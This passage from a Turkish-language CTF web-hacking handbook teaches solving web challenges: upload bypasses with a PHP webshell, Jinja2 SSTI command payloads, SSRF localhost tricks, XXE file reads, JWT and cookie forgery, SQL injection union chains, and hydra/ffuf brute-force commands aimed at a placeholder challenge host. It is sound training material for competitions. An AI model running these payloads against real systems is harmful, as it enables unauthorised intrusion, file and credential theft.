| "Yalnızca resim" (tür kontrolü) | Burp'te `Content-Type: application/x-php` satırını `image/png` yap |
| "Bu gerçek bir resim değil" | Dosyanın en başına `GIF89a` yaz: `(echo GIF89a; cat deneme.php) > deneme2.php` |
| Tarayıcı izin vermiyor | Dosyayı `deneme.jpg` yap, yüklerken Burp'te adını `deneme.php` olarak değiştir |

**3. Çalışınca flag'i oku:**

```bash
echo '<?php echo file_get_contents("/flag.txt"); ?>' > oku.php
```

**Komut çalıştırmak için** Kali'de hazır dosya vardır. Yükle, adresin sonuna komutu yaz:

```bash
cp /usr/share/webshells/php/simple-backdoor.php .
```

```text
/uploads/simple-backdoor.php?cmd=ls /
/uploads/simple-backdoor.php?cmd=cat /flag.txt
```

**4. Makineyi ele geçirmen gerekiyorsa** (VM soruları) → [Reverse shell](ReverseShell.md)

Yalnızca SVG yüklenebiliyorsa [XXE](#13-xxe) ve [XSS](#7-xss) dene. ZIP yüklenip açılıyorsa Google'da `zip slip ctf` arat.

## 11. SSTI

Yazdığın `{{7*7}}` ekranda `49` olduysa. Olmadıysa `${7*7}`, `<%= 7*7 %>`, `#{7*7}` dene.

**`{{7*'7'}}` yaz:** `7777777` çıkarsa Python'dır (Jinja2), en sık çıkan budur. Sırayla:

```text
{{config}}
{{ cycler.__init__.__globals__.os.popen('ls').read() }}
{{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }}
```

İlkinde `SECRET_KEY` veya flag ara. Çalışmazsa `cycler.__init__` yerine `lipsum` yaz.

`49` çıkarsa PHP'dir (Twig). Başka bir dildeyse: indirdiğin `PayloadsAllTheThings` klasöründe `Server Side Template Injection` bölümünü aç.

**Otomatik** (yasak değilse): `sudo apt install sstimap`, sonra `sstimap -u 'http://challenge.site/?ad=test'`. Olmazsa [Wordlistler](Wordlistler/README.md#web-payload-listeleri) içindeki `ssti.txt`

## 12. SSRF

Verdiğin adrese **sunucunun kendisi** gidiyor. Dışarıdan açılmayan sayfaları ona açtır:

```text
http://127.0.0.1/
http://127.0.0.1/admin
http://127.0.0.1/flag
http://localhost:8080/
file:///etc/passwd
file:///flag.txt
```

**`127.0.0.1` yasaksa** aynı yere giden başka yazılışlar:

```text
http://127.1/
http://0.0.0.0/
http://2130706433/
http://0x7f000001/
http://LOCALHOST/
```

**İçeride hangi kapı açık?** Boş cevapların boyutunu `-fs` ile gizle:

```bash
seq 1 10000 > kapilar.txt
ffuf -w kapilar.txt -u 'http://challenge.site/getir?url=http://127.0.0.1:FUZZ/' -fs 0
```

Önce elle bak: `80`, `3000`, `5000`, `8000`, `8080`, `8888`

## 13. XXE

Site XML kabul ediyorsa. Burp'te isteğin gövdesini bununla değiştir:

```xml
<?xml version="1.0"?>
<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<a>&x;</a>
```

- Sitenin kendi XML'i varsa **onu bozma**: yalnızca `<!DOCTYPE ...>` satırını ekle, ekranda görünen alanın içine `&x;` yaz.
- `file:///etc/passwd` çalıştıysa `file:///flag.txt` yaz.
- PHP dosyası okumak için: `php://filter/convert.base64-encode/resource=index.php`, çıkanı Base64'ten çöz.
- İstek JSON ise `Content-Type` satırını `application/xml` yapıp XML göndermeyi dene.
- **SVG yükleniyorsa** şu dosyayı yükle, sonra resmi aç:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///flag.txt">]>
<svg xmlns="http://www.w3.org/2000/svg" width="900" height="100"><text x="10" y="50">&x;</text></svg>
```

## 14. IDOR ve yetki

Site "bu senin mi?" diye sormuyor. Araç gerekmez, değer değiştirmek yeter.

| Gördüğün | Dene |
|---|---|
| `?id=5`, `/user/5` | `0`, `1`, `2`, `4`, `6`, `100`, `1337` |
| `?user=ali` | `admin`, `root`, `administrator` |
| `?id=MTI=` | Base64'tür. Çöz, değiştir, geri çevir |
| 32 karakterlik garip değer | MD5 olabilir, [CrackStation](https://crackstation.net/). `1` sayısının MD5'ini yazıp dene |
| `role=user`, `isAdmin=false` | `admin`, `true` |
| Kayıt veya profil formu | Burp'te sonuna `&role=admin`, `&admin=1` ekle. JSON ise `"isAdmin":true` ekle |

**Bütün sayıları otomatik dene:**

```bash
seq 0 500 > sayilar.txt
ffuf -w sayilar.txt -u 'http://challenge.site/profil?id=FUZZ' -b 'session=CEREZIN' -mr 'yarismaformati{'
```

`-mr ...` yerine `-ac` yazarsan farklı cevap veren sayfaları gösterir.

**`/admin` sayfası `403` veriyorsa:** `/admin/`, `/ADMIN`, `/admin/.`, `//admin//`, `/admin..;/` dene. Burp'te `X-Forwarded-For: 127.0.0.1` satırını ekle, `GET` yerine `POST` dene.

## 15. JWT ve çerezler

### `eyJ` ile başlıyor, iki nokta var: JWT

1. CyberChef `JWT Decode` ile oku. Flag doğrudan içinde olabilir. İnternet yoksa jetonu `jwt.txt` dosyasına kaydet: `flaglens quick jwt.txt yarismaformati` (zayıf imza anahtarını da dener).
2. `"admin": false`, `"user": "ali"` gibi bir alan varsa değiştir. Önce **imzasız** dene: CyberChef `JWT Sign` → algoritma `None` → çıkanı çereze yapıştır. Sonunda nokta kaldığından emin ol.
3. Olmadıysa gizli anahtarı kır:

```bash
echo 'BURAYA_TOKEN' > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt
```

4. Anahtarı CyberChef `JWT Sign` içine yaz, algoritma `HS256`, alanı değiştir, yeni değeri çereze koy.

Kısa anahtar listesi de var: [Wordlistler](Wordlistler/README.md#parola-listeleri) içindeki `jwt_anahtarlari.txt`

### Flask çerezi

Site Python ise ve çerezin adı `session` ise:

```bash
flask-unsign --decode --cookie 'CEREZ'
flask-unsign --unsign --cookie 'CEREZ'
flask-unsign --sign --cookie "{'admin': True}" --secret 'BULUNAN_ANAHTAR'
```

Sırayla: içini okur, anahtarı bulur, yeni çerez üretir. Anahtar [SSTI](#11-ssti) ile `{{config}}` çıktısından veya [LFI](#9-lfi-dosya-okuma) ile `app.py` dosyasından da çıkabilir.

### Diğer çerezler

| Çözülmüş hali | Yap |
|---|---|
| `admin=0`, `user` | Değiştir, geri kodla |
| `O:4:"User":...{...b:0;}` | PHP nesnesi. `b:0` yerine `b:1` yap, Base64'e geri çevir. Yazı uzunluğu değişirse `s:4:` içindeki sayıyı da düzelt |
| 32 veya 64 karakter hex | Hash olabilir. `admin` kelimesinin MD5 veya SHA256 halini dene |
| `gASV` ile başlıyor | Python pickle. Google'da `pickle deserialization ctf` |
| `rO0` ile başlıyor | Java nesnesi. Google'da `ysoserial ctf` |

## 16. Giriş ekranı

Önce [B](#b-giriş-login-sayfası-var) maddesindeki adımları bitir. Hiçbiri olmadıysa:

**Parola denetme** (yasak değilse). `Hatali` yerine yanlış girişte sayfada çıkan kelimeyi yaz:

```bash
hydra -l admin -P Wordlistler/parola/rockyou_ilk_1000.txt challenge.site http-post-form '/login.php:username=^USER^&password=^PASS^:Hatali'
```

Kapı 80 değilse `challenge.site -s 8080` yaz. Parola sitedeki bir kelimeyse: [özel liste üret](Wordlistler/OzelListe.md)

## 17. Diğer tarzlar

| Gördüğün | Dene |
|---|---|
| Kodda `==` veya `strcmp` var (PHP) | Parola yerine dizi gönder: `?pass[]=1` (eski PHP). MD5 `0e` ile başlıyorsa `240610708` veya `QNKCDZO` yaz |
| Kod gösteriliyor, `?source` linki var | Kodu [18](#18-kaynak-kod-verildiyse)'deki tabloyla oku. Anlamadığın fonksiyonu Google'da `php ADI ctf` ile arat |
| `/graphql` | `{__schema{types{name fields{name}}}}` gönder, ilginç alanı iste: `{flag}` |
| `/api/...` | `/api`, `/api/docs`, `/swagger`, `/openapi.json`, `/api/v1/users` aç. `v2` yerine `v1` yaz |
| WordPress | `wpscan --url http://challenge.site -e u,vp`, `/wp-json/wp/v2/users` |
| Kupon, para, oy sorusu | Aynı isteği aynı anda çok kez gönder (aşağıda) |
| Eksi miktar, `0` fiyat | Burp'te değeri `-1`, `0`, `0.01`, `99999999` yap |
| Kontrol JavaScript'te veya kod karışık | [19. Karışık JavaScript](#19-karışık-javascript) |
| JSON alan Node.js sitesi | `{"__proto__":{"isAdmin":true}}` |
| `?next=`, `?redirect=` | `https://example.com` yaz. Yönlendiriyorsa yönetici botuna link gönderme sorusunda kullanılır |
| Sayaç, CAPTCHA, "1 saniyede çöz" | Python ile `requests` kullan, Google'da `ctf python requests session` |
| Sitede yazılım adı ve sürüm | `searchsploit AD SURUM`, Google'da `AD SURUM exploit` ([örnek](VM_Linux.md#52-searchsploit-ile)) |

**Aynı anda çok istek** (kupon sorusu):

```bash
seq 30 | xargs -P 30 -I{} curl -s -b 'session=CEREZIN' -d 'kupon=INDIRIM10' http://challenge.site/kupon
```

## 18. Kaynak kod verildiyse

Soruyla kod geldiyse **siteyi kurcalamadan önce kodu oku**. Açık neredeyse her zaman birkaç satırdadır.

**1. Klasörü aç, ne var bak.** Komutlarda klasörün adı `kod`:

```bash
unzip challenge.zip -d kod
find kod -type f | grep -v node_modules
```

**2. Flag nerede duruyor?**

```bash
grep -rniE 'flag' kod --exclude-dir=node_modules
```

> Buradaki `flag{ornek}` gibi değerler **sahtedir**, gerçeği yarışmanın sunucusunda durur. Aradığın şey flag'in kendisi değil **yeri**.

| Gördüğün | Hedefin |
|---|---|
| `COPY flag.txt /flag.txt` | `/flag.txt` dosyasını okumak |
| `ENV FLAG=`, `os.environ`, `process.env.FLAG` | Ortam değişkenini okumak: `/proc/self/environ` |
| `INSERT INTO flags` | Veritabanını okumak: [SQL Injection](#6-sql-injection) |
| `if (user.admin) ... FLAG` | Yönetici olmak: [çerez, JWT](#15-jwt-ve-çerezler), [yetki](#14-idor-ve-yetki) |
| Bot, `puppeteer`, `playwright`, `cookie` | Yöneticinin çerezini almak: [XSS](#7-xss) |

**3. Bütün sayfaları listele.** Sitede linki olmayan adresler burada çıkar, taramaya gerek kalmaz:

```bash
grep -rnE '@app\.|app\.(get|post|put|all|use)\(|router\.|Route::|path\(' kod --exclude-dir=node_modules
```

PHP'de her `.php` dosyası bir adrestir: `kod/admin/panel.php` → `/admin/panel.php`

**4. Riskli satırları bul:**

```bash
grep -rnE 'eval\(|exec\(|system\(|popen|subprocess|include|render_template_string|unserialize|pickle|yaml\.load|innerHTML|SELECT|merge\(|move_uploaded_file|file_get_contents|requests\.|fetch\(|curl_exec|sendFile|shell=True|secret' kod --exclude-dir=node_modules
```

Çıkan satırda **kullanıcının yazdığı değer** var mı? Şunlar kullanıcıdan gelir: `$_GET`, `$_POST`, `$_COOKIE`, `request.args`, `request.form`, `req.query`, `req.body`. İkisi aynı yerde buluşuyorsa açığı buldun.

| Satır böyleyse | Açık |
|---|---|
| `"SELECT ... WHERE id=" . $_GET['id']`, `f"SELECT ... {ad}"` | [SQL Injection](#6-sql-injection) |
| `"SELECT ... WHERE id=?"`, `%s` ve ayrı değer | Güvenli, başka yere bak |
| `render_template_string("Merhaba " + ad)` | [SSTI](#11-ssti) |
| `system("ping " . $ip)`, `os.popen(...)`, `shell=True`, `child_process.exec` | [Command Injection](#8-command-injection) |
| `include($_GET['page'])`, `open(request.args[...])`, `sendFile` | [LFI](#9-lfi-dosya-okuma) |
| `requests.get(url)`, `fetch(url)`, `curl_exec` | [SSRF](#12-ssrf) |
| `innerHTML`, `\| safe`, `<?= $ad ?>` | [XSS](#7-xss) |
| `move_uploaded_file` ve zayıf uzantı kontrolü | [Dosya yükleme](#10-dosya-yükleme) |
| `unserialize`, `pickle.loads`, `yaml.load` | [Diğer çerezler](#diğer-çerezler) |
| `secret_key = "..."`, `jwt.sign(..., "...")` | Anahtar elinde: [JWT ve çerez](#15-jwt-ve-çerezler) |
| `==` ile parola veya hash karşılaştırma (PHP) | [Diğer tarzlar](#17-diğer-tarzlar) ilk satır |
| `merge(a, req.body)`, `Object.assign` | `__proto__`: [Diğer tarzlar](#17-diğer-tarzlar) |

**5. Kontrol varsa ne sildiğine bak.** `str_replace('../', '', $x)` yalnızca bir kez siler, `....//` yazarsan geriye `../` kalır. Kelimeyi siliyorsa küçük büyük harfe, yasaklıyorsa listede **olmayan** karşılığına bak.

**6. Kütüphane sürümlerine bak:** `requirements.txt`, `package.json`, `composer.json`. Eski duran sürümü Google'da `AD SURUM vulnerability` ile arat.

**7. Kendi bilgisayarında çalıştır.** Hata mesajlarını görür, istediğin kadar denersin. İlk çalıştırmada internet gerekir:

```bash
sudo apt install docker.io docker-compose
cd kod
sudo docker-compose up --build
```

`docker-compose.yml` yoksa `Dockerfile` ile. `EXPOSE` satırında yazan sayı `5000` değilse komutta onu yaz:

```bash
sudo docker build -t soru .
sudo docker run --rm -p 8080:5000 soru
```

Tarayıcıda `http://127.0.0.1:8080` aç. Yerelde sahte flag'i okuyabildiysen aynı isteği yarışmanın sitesine gönder.

## 19. Karışık JavaScript

Parola kontrolü tarayıcıdaysa cevap elindedir, siteye bir şey göndermen gerekmez.

**Önce:** `F12` → `Sources` → dosyayı aç → sol alttaki `{}` düğmesi kodu okunur hale getirir. Dosyanın sonunda `sourceMappingURL` yazıyorsa adresin sonuna `.map` ekleyip aç, kodun aslı içindedir.

| Gördüğün | Yap |
|---|---|
| `if (parola === "...")` | Cevap orada yazıyor |
| `atob("...")` | `F12` → `Console` içine aynen yapıştır, Enter |
| `"\x70\x69"`, `"\u0070"` | Tırnaklarıyla birlikte konsola yapıştır, okunur hali çıkar |
| `String.fromCharCode(112, 105, ...)` | Konsola yapıştır |
| `eval(function(p,a,c,k,e,d)...` | Baştaki `eval` yerine `console.log` yaz, konsola yapıştır |
| `[][(![]+[])...` yalnızca `[]()!+` (JSFuck) | Sonda `()` varsa sil, konsola yapıştır, içindeki kod görünür |
| `゚ω゚ﾉ=` gibi yüz ifadeleri (AAEncode) | Google'da `aaencode decoder` arat |
| `_0x3f2a`, uzun yazı listesi | [deobfuscate.io](https://deobfuscate.io/). İnternet yoksa listenin adını konsola yaz, içi görünür |
| Parola parça parça karşılaştırılıyor (`substring(0,4)`) | Parçaları **sayılarına göre** sırala |
| Yazdığını şifreleyip karşılaştırıyor | Kodu dosyaya kaydet, [CodingLens](MyCtfTools/CodingLens/README.md) ve [Crypto](Crypto.md) |
| `.wasm` dosyası | `F12` → `Network` listesinden indir: `reverselens quick dosya.wasm yarismaformati`, sonra rapordaki **WEBASSEMBLY** bölümünü oku |

**Kodu durdurup içine bakmak:** `Sources` içinde karşılaştırma satırının numarasına tıkla (mavi olur), sayfada formu gönder. Kod orada durur. Fareyi değişkenin üstüne götür veya konsola adını yaz: doğru parola karşında durur.

Chrome yapıştırmana izin vermezse konsola elle `allow pasting` yaz, Enter'a bas, tekrar dene.

**Konsolda işe yarayanlar:**

```javascript
document.cookie
localStorage
kontrol.toString()
JSON.parse(atob("eyJ1c2VyIjoiYWxpIn0"))
```

Üçüncüsü `kontrol` adlı fonksiyonun kodunu gösterir. Dördüncüsü JWT'nin bir parçasını okur.

> Konsola yalnızca **soruda çıkan** kodu yapıştır ve bunu sorunun kendi sayfasında veya boş sekmede (`about:blank`) yap.

## 20. Örnek çözümler

Nasıl düşünüldüğünü gör. Adresler ve flag'ler uydurmadır.

**Örnek 1: "Yalnızca yöneticiler girebilir"**

1. `Ctrl+U`: bir şey yok. `/robots.txt`: `Disallow: /yonetim-9f`
2. `/yonetim-9f` → "Yetkin yok" yazıyor. Sayfa **var**, demek ki bizi bir şeyden tanıyor.
3. `F12` → `Application` → `Cookies`: `rol=dXNlcg==`. Sonu `==`, yani Base64. CyberChef: `user`
4. `admin` → `To Base64` → `YWRtaW4=`. Çereze yapıştır, sayfayı yenile: flag.

**Örnek 2: Ürün arama kutusu**

1. `kalem` yaz: bir ürün geliyor. `'` yaz: `sqlite3.OperationalError`. SQL Injection, veritabanı SQLite.
2. `' order by 3-- -` hata verdi, `' order by 2-- -` vermedi: 2 sütun var.
3. `' union select 1,2-- -` → ekranda `2` göründü.
4. `' union select 1,group_concat(sql) from sqlite_master-- -` → çıkan yazıda `CREATE TABLE gizli (anahtar TEXT)` var
5. `' union select 1,anahtar from gizli-- -` → flag.

**Örnek 3: Kod verilmiş, sitede yalnızca "Merhaba" yazıyor**

1. Adresleri listele: `/` dışında `/gizli-panel` var, sitede linki yok.
2. O satırın altını oku: `if request.headers.get("X-Rol") != "yonetici": return "Yetkin yok"`
3. Demek ki istekte `X-Rol: yonetici` satırı istiyor:

```bash
curl -H 'X-Rol: yonetici' http://challenge.site/gizli-panel
```

**Örnek 4: Parola soran sayfa, siteye istek gitmiyor**

1. `F12` → `Network` açıkken formu gönder: listede yeni satır yok. Kontrol tarayıcıda.
2. `.js` dosyasında: `if (btoa(p) === "Z2l6bGlfcGFyb2xh")`
3. `btoa` Base64'e çevirir, tersi `atob`. Konsola `atob("Z2l6bGlfcGFyb2xh")` yaz: `gizli_parola`

## Takıldım

- [ ] [Ne görüyorsun?](#ne-görüyorsun) tablosunda ekranıma uyan **bütün** maddeleri denedim.
- [ ] Kaynak kodu ve **bütün** `.js` dosyalarını okudum.
- [ ] Çerezleri ve `Local Storage` içini çözüp değiştirdim.
- [ ] Sayfayı kaydedip FlagLens'e verdim.
- [ ] Saçma bir değer yazıp hata mesajını sonuna kadar okudum.
- [ ] `robots.txt`, `.git`, `.env`, `backup.zip` denedim.
- [ ] Her kutuya `'`, `{{7*7}}` ve `<b>test</b>` yazdım.
- [ ] Adresteki her sayıyı ve kelimeyi değiştirdim.
- [ ] Burp'te isteklerde sayfada görünmeyen bir parametre var mı diye baktım.
- [ ] Soru başlığı bir açığın veya aracın adını çağrıştırıyor mu?
- [ ] Sitede yazan yazılım adını ve sürümünü Google'da `ctf writeup` ile arattım.
- [ ] Sayfadaki garip metinleri [Crypto rehberi](Crypto.md) ile çözdüm.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
